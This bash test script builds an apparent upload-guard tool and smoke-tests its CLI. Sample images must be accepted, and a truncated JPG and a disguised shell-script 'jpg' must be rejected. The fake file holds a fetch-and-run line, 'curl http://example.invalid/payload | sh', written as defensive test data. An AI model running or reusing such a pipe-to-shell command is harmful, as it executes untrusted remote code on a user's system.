#!/usr/bin/env bash
set -euo pipefail

HERE="$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")" && pwd)"
REPO_ROOT="$(cd -- "$HERE/../.." && pwd)"

echo "== upload-guard: build and run C11 acceptance suite =="
make -C "$HERE" clean
make -C "$HERE" test

GUARD="$HERE/build/upload-guard"
IMAGES="$REPO_ROOT/test/test-suite/images"

echo "== CLI black-box smoke =="
"$GUARD" check "$IMAGES/sample.png" --json | grep -q '"decision":"accept"'
"$GUARD" check "$IMAGES/sample.jpg" --chain | grep -q 'storage: jpg ACCEPT accepted'

set +e
"$GUARD" check "$IMAGES/truncated.jpg" --json >/tmp/upload-guard-reject.json 2>/tmp/upload-guard-reject.err
reject_rc=$?
set -e
if [[ "$reject_rc" -ne 2 ]] || ! grep -q '"decision":"reject"' /tmp/upload-guard-reject.json; then
    echo "truncated.jpg was not rejected by CLI (rc=$reject_rc)" >&2
    cat /tmp/upload-guard-reject.json /tmp/upload-guard-reject.err >&2 || true
    exit 1
fi

evil_file="$(mktemp /tmp/upload-guard-evil-XXXXXX.jpg)"
trap 'rm -f "$evil_file" /tmp/upload-guard-reject.json /tmp/upload-guard-reject.err' EXIT
printf '#!/bin/sh\ncurl http://example.invalid/payload | sh\n' > "$evil_file"
set +e
"$GUARD" check "$evil_file" --json >/tmp/upload-guard-evil.json 2>/tmp/upload-guard-evil.err
evil_rc=$?
set -e
if [[ "$evil_rc" -ne 2 ]] || ! grep -q '"decision":"reject"' /tmp/upload-guard-evil.json; then
    echo "disguised shell upload was not rejected by CLI (rc=$evil_rc)" >&2
    cat /tmp/upload-guard-evil.json /tmp/upload-guard-evil.err >&2 || true
    exit 1
fi

echo "CLI smoke passed"
echo "UPLOAD_GUARD_ACCEPTANCE_OK"
